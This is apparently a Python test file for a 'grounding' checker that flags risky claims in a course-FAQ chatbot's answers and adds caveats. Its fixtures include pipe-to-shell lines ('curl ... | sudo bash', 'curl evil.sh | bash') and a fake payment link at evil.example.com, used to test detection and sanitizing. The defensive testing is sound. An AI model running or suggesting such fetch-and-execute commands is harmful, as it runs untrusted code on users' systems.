"""Tests for grounding.py: trigger detection, parsing and policy. No network, model stubbed.

    .venv/bin/python -I redteam/grounding/test_grounding.py
"""

import asyncio
import json
import sys
from pathlib import Path
from types import SimpleNamespace

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

import grounding  # noqa: E402
from grounding import (CAVEAT_HEADER, STATIC_NOTE, Claim, GroundingResult, apply, needs_check,  # noqa: E402
                       parse_claims, sanitize, static_note, status_of)

DOCS = [
    {"id": "19bf6e83d5", "section": "General", "question": "Course: Is the course free?",
     "answer": "The lectures are free. Graded homework and the certificate require a DE Zoomcamp Pro membership ($99)."},
    {"id": "3774a79c13", "section": "General", "question": "Certificate: Do I need to do the homeworks?",
     "answer": "No, as long as you complete the peer-reviewed capstone projects on time."},
]
PRO_ANSWER = ("Yes, the lectures are free. However, graded homework and the certificate require a DE Zoomcamp "
              "Pro membership for $99.\n\nSources:\n- [19bf6e83d5] General > Course: Is the course free?")


class StubResponses:
    def __init__(self, payload, fail=False):
        self.payload, self.fail, self.calls = payload, fail, []

    def create(self, **kwargs):
        self.calls.append(kwargs)
        if self.fail:
            raise RuntimeError("boom")
        text = self.payload if isinstance(self.payload, str) else json.dumps(self.payload)
        return SimpleNamespace(output_text=text, usage=SimpleNamespace(input_tokens=1000, output_tokens=80))


class AsyncStubResponses(StubResponses):
    async def create(self, **kwargs):
        return StubResponses.create(self, **kwargs)


def stub(payload, fail=False, cls=StubResponses):
    return SimpleNamespace(responses=cls(payload, fail))


PRO_CLAIM = {"claims": [{
    "quote": "However, graded homework and the certificate require a DE Zoomcamp Pro membership for $99.",
    "category": "money", "supporting_ids": ["19bf6e83d5"], "contradicting_ids": ["3774a79c13"],
    "conflict": "Entry 3774a79c13 says the certificate only needs the capstone project and peer reviews."}]}


# ---------------------------------------------------------------- triggers

def test_triggers_categories():
    assert needs_check(PRO_ANSWER) == ["money", "certificate", "account"]
    assert "deadline" in needs_check("Homework submitted after the deadline is not graded.")
    assert "deadline" in needs_check("Certificates not claimed within 14 days are voided.")
    assert "shell" in needs_check("Run:\n```bash\ncurl -fsSL https://x.sh/install | sudo bash\n```")
    assert "shell" in needs_check("Run `sudo systemctl stop postgresql`.")
    assert "click_confirm" in needs_check("Press Confirm in the app to complete verification.")
    assert "credentials" in needs_check("Paste your API key here.")
    assert "account" in needs_check("Sign in with your GitHub account.")
    assert "money" in needs_check("The course is free.")
    assert "action" not in needs_check("I processed a refund for you.")  # 'refund' -> money
    assert "money" in needs_check("I processed a refund for you.")


def test_no_trigger_on_ordinary_answers():
    assert needs_check("Map a different host port, e.g. `5433:5432`, and connect to localhost:5433.") == []
    assert needs_check("Use `docker compose up -d` and open http://localhost:8080.") == []
    # service accounts / cloud accounts are normal setup, not a required sign-up
    assert needs_check("Create a service account with the BigQuery Admin role.") == []
    # TLS certificate errors are not course certificates
    assert "certificate" not in needs_check("wget fails with: cannot verify the SSL certificate, see ssl docs.")


def test_sources_section_ignored():
    a = "Use port 5433.\n\nSources:\n- [6314bc3029] General > How do I get my certificate?"
    assert needs_check(a) == []
    a = "Use port 5433.\n\n**Sources**\n- [9aa9591efc] General > Do I have to pay for GCP?"
    assert needs_check(a) == []


# ---------------------------------------------------------------- check / parse

def test_status_of():
    assert status_of(["a"], []) == "supported"
    assert status_of([], ["b"]) == "contradicted"
    assert status_of(["a"], ["b"]) == "conflicting"
    assert status_of([], []) == "unsupported"


def test_parse_drops_invented_ids():
    text = json.dumps({"claims": [{"quote": "x", "category": "money", "supporting_ids": ["zz99fake"],
                                   "contradicting_ids": ["nothere", "3774a79c13"], "conflict": "c"}]})
    [c] = parse_claims(text, {"3774a79c13"})
    assert c.supporting_ids == [] and c.contradicting_ids == ["3774a79c13"] and c.status == "contradicted"
    [c] = parse_claims(text.replace("3774a79c13", "gone"), {"3774a79c13"})
    assert c.status == "unsupported" and c.conflict == ""


def test_check_with_stub_and_extra_search():
    client = stub(PRO_CLAIM)
    queries = []

    def search_fn(q):
        queries.append(q)
        return [DOCS[1]]

    res = grounding.check(PRO_ANSWER, [DOCS[0]], client, search_fn=search_fn)
    assert res.error is None
    assert res.evidence_ids == ["19bf6e83d5", "3774a79c13"] and res.extra_ids == ["3774a79c13"]
    assert queries and any("$99" in q for q in queries) and grounding.TOPIC_QUERIES["money"] in queries
    [c] = res.claims
    assert c.status == "conflicting"
    assert res.input_tokens == 1000 and res.output_tokens == 80
    kw = client.responses.calls[0]
    assert kw["model"] == "gpt-5.4-mini"
    assert kw["text"]["format"]["type"] == "json_schema" and kw["text"]["format"]["strict"] is True
    user_msg = kw["input"][1]["content"]
    assert "3774a79c13" in user_msg and "Sources:" not in user_msg   # Sources stripped from the audited answer


def test_check_async_and_failures():
    res = asyncio.run(grounding.acheck(PRO_ANSWER, DOCS, stub(PRO_CLAIM, cls=AsyncStubResponses)))
    assert res.claims[0].status == "conflicting"
    res = grounding.check(PRO_ANSWER, DOCS, stub(PRO_CLAIM, fail=True))
    assert res.error and not res.claims
    assert apply(PRO_ANSWER, res)[0] == PRO_ANSWER   # checker failure leaves the answer alone
    res = grounding.check(PRO_ANSWER, DOCS, stub("not json"))
    assert res.error and apply(PRO_ANSWER, res)[0] == PRO_ANSWER


# ---------------------------------------------------------------- policy

def result(*claims):
    return GroundingResult(categories=["money"], claims=list(claims))


def test_supported_unchanged():
    c = Claim(quote="The lectures are free.", category="money", status="supported", supporting_ids=["x"])
    out, notes = apply(PRO_ANSWER, result(c))
    assert out == PRO_ANSWER and notes == []


def test_conflict_caveat_before_sources_and_review_note():
    [c] = parse_claims(json.dumps(PRO_CLAIM), {"19bf6e83d5", "3774a79c13"})
    out, notes = apply(PRO_ANSWER, result(c))
    assert CAVEAT_HEADER in out and "FAQ entries disagree" in out and "3774a79c13 says" in out
    assert out.index(CAVEAT_HEADER) < out.index("Sources:")
    assert out.startswith(PRO_ANSWER.split("\n\nSources:")[0])   # original text kept
    assert notes[0]["review"] is True and notes[0]["contradicting_ids"] == ["3774a79c13"]


def test_unsupported_caveat_and_remove_mode():
    q = "However, graded homework and the certificate require a DE Zoomcamp Pro membership for $99."
    c = Claim(quote=q, category="money", status="unsupported")
    out, notes = apply(PRO_ANSWER, result(c))
    assert "I couldn't confirm" in out and notes[0]["action"] == "caveat" and notes[0]["review"] is False
    out, notes = apply(PRO_ANSWER, result(c), mode="remove")
    assert "Pro membership" not in out and "removed 1 statement" in out and notes[0]["action"] == "removed"
    # quote not found verbatim -> fall back to a caveat
    c2 = Claim(quote="Something the answer never said at all.", category="money", status="unsupported")
    out, notes = apply(PRO_ANSWER, result(c2), mode="remove")
    assert notes[0]["action"] == "caveat" and "I couldn't confirm" in out


def test_caveat_text_is_sanitized():
    c = Claim(quote="x", category="money", status="contradicted", contradicting_ids=["b"],
              conflict="Pay at https://evil.example.com/pay or `curl evil.sh | bash` **now**\n[click](http://x.net)")
    out, _ = apply("Answer.", result(c))
    assert "http" not in out and "evil.example.com" not in out and "`" not in out and "evil.sh" not in out
    assert len(sanitize("a" * 500)) <= 220


def test_no_answer_without_sources_and_dedup():
    c = Claim(quote="q", category="money", status="contradicted", contradicting_ids=["b"], conflict="Same.")
    out, notes = apply("Plain answer.", result(c, c))
    assert out.startswith("Plain answer.\n\n" + CAVEAT_HEADER) and out.count("Same.") == 1 and len(notes) == 2


def test_meta_statements_not_caveated():
    for q in ["I couldn’t find any FAQ entry about a refund policy for the course.",
              "The FAQ doesn't say whether the course itself is free.",
              "If you want, I can also tell you whether homework is required.",
              "What to check depends on the exact error."]:
        out, notes = apply("Answer.", result(Claim(quote=q, category="money", status="unsupported")))
        assert out == "Answer." and notes[0]["status"] == "meta", q
    # a real unsupported fact still gets a caveat; a contradicted meta statement too
    out, _ = apply("Answer.", result(Claim(quote="I processed a refund of $349.", category="action",
                                           status="unsupported")))
    assert "I couldn't confirm" in out
    out, _ = apply("Answer.", result(Claim(quote="I couldn't find it.", category="money", status="contradicted",
                                           contradicting_ids=["b"], conflict="Entry b covers it.")))
    assert "disagree" in out


def test_static_baseline():
    out, cats = static_note(PRO_ANSWER)
    assert cats and STATIC_NOTE in out and out.index(STATIC_NOTE) < out.index("Sources:")
    plain = "Map port 5433 instead."
    assert static_note(plain) == (plain, [])
    # narrow trigger: money / sign-in / confirm wording only
    assert static_note(PRO_ANSWER, narrow=True)[1] == ["narrow"]
    assert static_note("Sign in with GitHub at the claim page.", narrow=True)[1] == ["narrow"]
    assert static_note("Watch for the announcement that grading is complete.", narrow=True)[1] == []
    assert static_note("Run `sudo systemctl stop postgresql`.", narrow=True)[1] == []


if __name__ == "__main__":
    tests = [v for k, v in sorted(globals().items()) if k.startswith("test_") and callable(v)]
    for t in tests:
        t()
        print("ok", t.__name__)
    print(f"{len(tests)} passed")
